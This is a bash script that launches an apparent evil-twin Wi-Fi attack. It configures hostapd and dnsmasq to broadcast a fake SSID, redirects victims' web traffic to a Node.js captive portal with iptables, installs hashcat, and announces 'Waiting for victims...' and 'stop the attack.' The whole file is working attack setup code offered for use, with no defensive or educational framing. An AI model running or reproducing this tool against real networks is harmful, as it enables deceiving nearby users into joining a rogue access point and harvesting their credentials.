#!/bin/bash

# Configuration
INTERFACE="wlan0"
GATEWAY_IP="10.0.0.1"
PORTAL_PORT="3000"
HOSTAPD_CONF="hostapd.conf"
DNSMASQ_CONF="dnsmasq.conf"

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

# Helper for logging
log() {
    echo -e "${GREEN}[+]${NC} $1"
}

warn() {
    echo -e "${YELLOW}[!]${NC} $1"
}

error() {
    echo -e "${RED}[ERROR]${NC} $1"
    exit 1
}

# Check for root
if [ "$EUID" -ne 0 ]; then 
  error "Please run as root (sudo ./start.sh)"
fi

# Cleanup Function
cleanup() {
    echo ""
    warn "Stopping services and cleaning up..."

    # Kill processes
    if [ -n "$HOSTAPD_PID" ]; then
        kill $HOSTAPD_PID 2>/dev/null
        log "Stopped hostapd"
    fi

    if [ -n "$DNSMASQ_PID" ]; then
        kill $DNSMASQ_PID 2>/dev/null
        log "Stopped dnsmasq"
    fi

    if [ -n "$NODE_PID" ]; then
        kill $NODE_PID 2>/dev/null
        log "Stopped Node.js server"
    fi

    # Remove IP assignment
    ip addr del $GATEWAY_IP/24 dev $INTERFACE 2>/dev/null
    log "Removed IP from $INTERFACE"

    # Remove iptables rule
    iptables -t nat -D PREROUTING -i $INTERFACE -p tcp --dport 80 -j REDIRECT --to-port $PORTAL_PORT 2>/dev/null
    log "Removed iptables rule"

    # Disable forwarding (Optional: Assumes it was off)
    sysctl -w net.ipv4.ip_forward=0 > /dev/null
    log "Disabled IP forwarding"

    # Bring down interface
    ip link set $INTERFACE down
    log "Interface $INTERFACE set to down"

    log "Cleanup complete. Goodbye!"
    exit 0
}

# Trap signals for cleanup
trap cleanup SIGINT SIGTERM

# 1. Dependency Check
log "Checking dependencies..."
DEPS=("hostapd" "dnsmasq" "node" "npm" "hashcat")
for dep in "${DEPS[@]}"; do
    if ! command -v $dep &> /dev/null; then
        warn "$dep is missing."
        read -p "Install $dep now? [Y/n] " -n 1 -r
        echo
        if [[ $REPLY =~ ^[Yy]?$ ]]; then
            apt update && apt install -y $dep
        else
            error "$dep is required to run this script."
        fi
    fi
done

# 1.5 Choose SSID
log "Configure Network Name (SSID) to broadcast:"
read -p "Enter SSID name (default: 'WiFi'): " USER_SSID
SSID=${USER_SSID:-"WiFi"}
log "Using SSID: '$SSID'"

# 2. Interface Selection
# Check if wlan0 exists, otherwise list and ask
if ! ip link show "$INTERFACE" &> /dev/null; then
    warn "Default interface '$INTERFACE' not found."
    echo "Available wireless interfaces:"
    iw dev | grep Interface | awk '{print $2}'
    read -p "Enter your wireless interface name: " USER_IFACE
    if [ -z "$USER_IFACE" ]; then
        error "No interface provided."
    fi
    INTERFACE=$USER_IFACE
fi
log "Using interface: $INTERFACE"

# 3. Update Configuration Files
# We sed the conf files to ensure they match the chosen interface
log "Configuring $HOSTAPD_CONF and $DNSMASQ_CONF for $INTERFACE..."
sed -i "s/^interface=.*/interface=$INTERFACE/" $HOSTAPD_CONF
sed -i "s/^interface=.*/interface=$INTERFACE/" $DNSMASQ_CONF
sed -i "s|^ssid=.*|ssid=$SSID|" $HOSTAPD_CONF


# 4. Network Setup
log "Setting up network..."
ip link set $INTERFACE down
ip addr flush dev $INTERFACE
ip addr add $GATEWAY_IP/24 dev $INTERFACE
ip link set $INTERFACE up
log "Assigned $GATEWAY_IP to $INTERFACE"

log "Enabling IP forwarding..."
sysctl -w net.ipv4.ip_forward=1 > /dev/null

log "Setting up iptables redirection..."
iptables -t nat -A PREROUTING -i $INTERFACE -p tcp --dport 80 -j REDIRECT --to-port $PORTAL_PORT


# 5. Start Services
log "Starting hostapd..."
hostapd $HOSTAPD_CONF > /dev/null 2>&1 &
HOSTAPD_PID=$!
sleep 2
if ! ps -p $HOSTAPD_PID > /dev/null; then
    error "hostapd failed to start. Check your adapter's AP mode support."
fi
log "hostapd running (PID: $HOSTAPD_PID)"

log "Starting dnsmasq..."
dnsmasq -C $DNSMASQ_CONF -d > /dev/null 2>&1 &
DNSMASQ_PID=$!
sleep 1
if ! ps -p $DNSMASQ_PID > /dev/null; then
    kill $HOSTAPD_PID
    error "dnsmasq failed to start."
fi
log "dnsmasq running (PID: $DNSMASQ_PID)"

# 6. Start Node Server
log "Starting Captive Portal Server..."
# Install npm deps if needed
if [ ! -d "node_modules" ]; then
    log "First run detected. Installing npm dependencies..."
    npm install
fi

log "Server running. Waiting for victims..."
log "Press Ctrl+C to stop the attack."

node server.js &
NODE_PID=$!

# Wait for the node process (keeps script running)
wait $NODE_PID
